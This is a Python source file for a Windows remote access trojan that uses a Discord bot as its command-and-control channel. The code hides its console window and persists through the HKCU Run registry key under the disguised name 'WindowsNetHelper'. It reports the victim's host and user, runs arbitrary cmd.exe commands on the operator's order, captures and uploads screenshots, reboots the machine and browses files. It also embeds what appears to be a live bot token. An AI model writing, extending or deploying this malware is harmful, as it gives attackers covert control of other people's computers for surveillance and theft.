# msf_companion_bg.py ─ Real Discord C2 bot (no sim commands) - 2026 fixed
# Fixed: AttributeError on bot.loop before async context
# Only functional commands: exec/shell, screenshot, reboot, info/fs
# Survives reboot via startup, logs everything reliably

import discord
from discord.ext import commands, tasks
import os
import sys
import time
import asyncio
import winreg as reg
import platform
import getpass
import threading
import ctypes
import subprocess
from pathlib import Path
import logging
from datetime import datetime

try:
    from PIL import ImageGrab  # pip install pillow
    SCREENSHOT_AVAILABLE = True
except ImportError:
    SCREENSHOT_AVAILABLE = False

# ─── CONFIG ──────────────────────────────────────────────────────────────────
BOT_TOKEN = "MTQ4NTY0NDU0NzIxMTEzMzA0OQ.GEKnku.yhRchuVN8LJSbBv9U2L5_gK7oM34euDOpoomTg"
NOTIFY_CHANNEL = 1371162075812073743  # your real channel ID

LOG_FILE = r"C:\Users\Public\WindowsNetHelper.log"

logging.basicConfig(
    filename=LOG_FILE,
    level=logging.DEBUG,
    format="%(asctime)s | %(levelname)s | %(message)s",
    datefmt="%Y-%m-%d %H:%M:%S"
)
logger = logging.getLogger("C2Bot")

intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix="!", intents=intents, help_command=None)

def hide_window():
    try:
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    except:
        pass

def add_to_startup():
    try:
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        key = reg.OpenKey(reg.HKEY_CURRENT_USER, key_path, 0, reg.KEY_SET_VALUE)
        exe_path = sys.executable
        script_path = os.path.abspath(sys.argv[0])
        value = f'"{exe_path}" "{script_path}"'
        reg.SetValueEx(key, "WindowsNetHelper", 0, reg.REG_SZ, value)
        reg.CloseKey(key)
        logger.info("Added to startup (HKCU\\Run)")
    except Exception as e:
        logger.error(f"Startup persistence failed: {e}")

def log_and_notify(msg: str, level="INFO"):
    # Always log to file
    if level == "INFO":
        logger.info(msg)
    elif level == "ERROR":
        logger.error(msg)
    elif level == "DEBUG":
        logger.debug(msg)
    
    # Only attempt channel send if we can safely check the loop
    try:
        if hasattr(bot, 'loop') and bot.loop and bot.loop.is_running():
            async def send_log():
                try:
                    channel = bot.get_channel(NOTIFY_CHANNEL)
                    if channel:
                        await channel.send(f"**[LOG]** {msg}")
                except Exception as send_e:
                    logger.error(f"Failed to send log to channel: {send_e}")
            asyncio.run_coroutine_threadsafe(send_log(), bot.loop)
    except Exception:
        # Silent fail if loop not ready yet — file log is enough
        pass

@bot.event
async def on_ready():
    hide_window()
    add_to_startup()
    log_and_notify(f"Bot alive → Target: {platform.node()} | User: {getpass.getuser()} | PID: {os.getpid()}")
    channel = bot.get_channel(NOTIFY_CHANNEL)
    if channel:
        embed = discord.Embed(
            title="Session opened",
            description="```[+] New python session```",
            color=0x00aa00,
            timestamp=discord.utils.utcnow()
        )
        embed.add_field(name="Target", value=f"`{platform.node()}`", inline=True)
        embed.add_field(name="User", value=f"`{getpass.getuser()}`", inline=True)
        embed.add_field(name="PID", value=f"`{os.getpid()}`", inline=True)
        await channel.send(embed=embed)
    status_loop.start()

@tasks.loop(minutes=20)
async def status_loop():
    log_and_notify("Heartbeat")
    channel = bot.get_channel(NOTIFY_CHANNEL)
    if channel:
        embed = discord.Embed(
            title="Heartbeat",
            description="```[+] Session responsive```",
            color=0x00ff88,
            timestamp=discord.utils.utcnow()
        )
        embed.set_footer(text=f"Target: {platform.node()} • PID: {os.getpid()}")
        await channel.send(embed=embed)

# ─── Core execution helper ───────────────────────────────────────────────────
async def run_cmd(ctx, cmd: str, shell=False, timeout=60):
    try:
        result = await asyncio.to_thread(
            subprocess.run,
            cmd if shell else ["cmd.exe", "/c"] + cmd.split(),
            capture_output=True,
            text=True,
            timeout=timeout,
            shell=shell,
            cwd=os.getcwd(),
            env=os.environ.copy()
        )
        output = (result.stdout + result.stderr).strip() or "(no output)"
        log_and_notify(f"Exec: {cmd} | Exit: {result.returncode} | Out len: {len(output)}")
        return f"```> {cmd}\n{output}\nExit: {result.returncode}```"
    except subprocess.TimeoutExpired:
        log_and_notify(f"Timeout: {cmd}", "ERROR")
        return f"```[-] Timed out after {timeout}s```"
    except Exception as e:
        log_and_notify(f"Exec fail: {cmd} | {e}", "ERROR")
        return f"```[-] Error: {str(e)}```"

# ─── Commands (unchanged except for safety) ──────────────────────────────────
@bot.command(name="help")
async def cmd_help(ctx):
    help_text = (
        "Available Commands\n"
        "==================\n"
        "!shell <cmd> / !exec <cmd> → Run any cmd.exe command\n"
        "!ss / !screenshot         → Capture & upload screen\n"
        "!reboot                   → Restart machine now\n"
        "\nInfo / FS\n"
        "!getuid                   → Current username\n"
        "!sysinfo                  → System details\n"
        "!pwd                      → Current directory\n"
        "!ls / !dir                → List files\n"
        "!cd <path>                → Change directory"
    )
    await ctx.send(f"```{help_text}```")

@bot.command()
async def shell(ctx, *, command: str = None):
    if not command or not command.strip():
        await ctx.send("```No command provided```")
        return
    output = await run_cmd(ctx, command)
    await ctx.send(output)

@bot.command(name="exec")
async def exec_alias(ctx, *, command: str):
    await shell(ctx, command=command)

@bot.command()
async def ss(ctx):
    await screenshot(ctx)

@bot.command()
async def screenshot(ctx):
    if not SCREENSHOT_AVAILABLE:
        log_and_notify("Screenshot req but PIL missing", "ERROR")
        await ctx.send("```[-] Pillow not installed```")
        return
    try:
        log_and_notify("Capturing screen")
        img = ImageGrab.grab()
        temp_path = os.path.join(os.getenv("TEMP", "."), f"scr_{int(time.time())}.png")
        img.save(temp_path, "PNG")
        log_and_notify(f"Saved: {temp_path}")
        channel = bot.get_channel(NOTIFY_CHANNEL)
        if channel:
            with open(temp_path, "rb") as f:
                await channel.send(
                    content=f"**Screen from {platform.node()} @ {getpass.getuser()}**",
                    file=discord.File(f, filename="screen.png")
                )
        os.remove(temp_path)
        log_and_notify("Screenshot sent & cleaned")
        await ctx.send("```[+] Screen captured & sent```")
    except Exception as e:
        log_and_notify(f"Screenshot fail: {e}", "ERROR")
        await ctx.send(f"```[-] Error: {str(e)}```")

@bot.command()
async def reboot(ctx):
    log_and_notify("Reboot requested")
    try:
        subprocess.run(["shutdown", "/r", "/t", "0"], check=True)
        await ctx.send("```[+] Rebooting now```")
        log_and_notify("shutdown /r /t 0 executed")
    except Exception as e:
        log_and_notify(f"Reboot fail: {e}", "ERROR")
        await ctx.send(f"```[-] Error: {str(e)} (may need admin)```")

@bot.command()
async def getuid(ctx):
    await ctx.send(f"```> getuid\n{getpass.getuser()}```")

@bot.command()
async def sysinfo(ctx):
    info = f"""Computer : {platform.node()}
OS : {platform.system()} {platform.release()}
Build : {platform.version()}
Arch : {platform.architecture()[0]}
User : {getpass.getuser()}
PID : {os.getpid()}
CWD : {os.getcwd()}"""
    await ctx.send(f"```{info}```")

@bot.command()
async def pwd(ctx):
    await ctx.send(f"```> pwd\n{os.getcwd()}```")

@bot.command()
async def ls(ctx):
    try:
        files = "\n".join(os.listdir())
        await ctx.send(f"```> dir\n{files or '(empty)'}```")
    except Exception as e:
        await ctx.send(f"```[-] Error: {str(e)}```")

@bot.command()
async def dir(ctx):
    await ls(ctx)

@bot.command()
async def cd(ctx, *, path: str = None):
    if not path:
        await ctx.send("```Usage: !cd <path>```")
        return
    try:
        os.chdir(path)
        await ctx.send(f"```> cd {path}\nNow: {os.getcwd()}```")
    except Exception as e:
        await ctx.send(f"```[-] Error: {str(e)}```")

@bot.command()
async def exit(ctx):
    log_and_notify("Exit received - shutting down")
    await ctx.send("```[*] Session closed```")
    await bot.close()

@bot.command()
async def quit(ctx):
    await ctx.invoke(bot.get_command("exit"))

# ─── Keep-alive ──────────────────────────────────────────────────────────────
def eternal_sleep():
    while True:
        time.sleep(86400)

if __name__ == "__main__":
    hide_window()
    threading.Thread(target=eternal_sleep, daemon=True).start()
    
    # Log startup synchronously (file only — loop not ready yet)
    logger.info("Main started - entering bot.run loop")
    
    while True:
        try:
            bot.run(BOT_TOKEN, reconnect=True)
        except discord.errors.LoginFailure:
            print("Bad token")
            sys.exit(1)
        except Exception as e:
            print(f"Error: {e}")
            time.sleep(600)
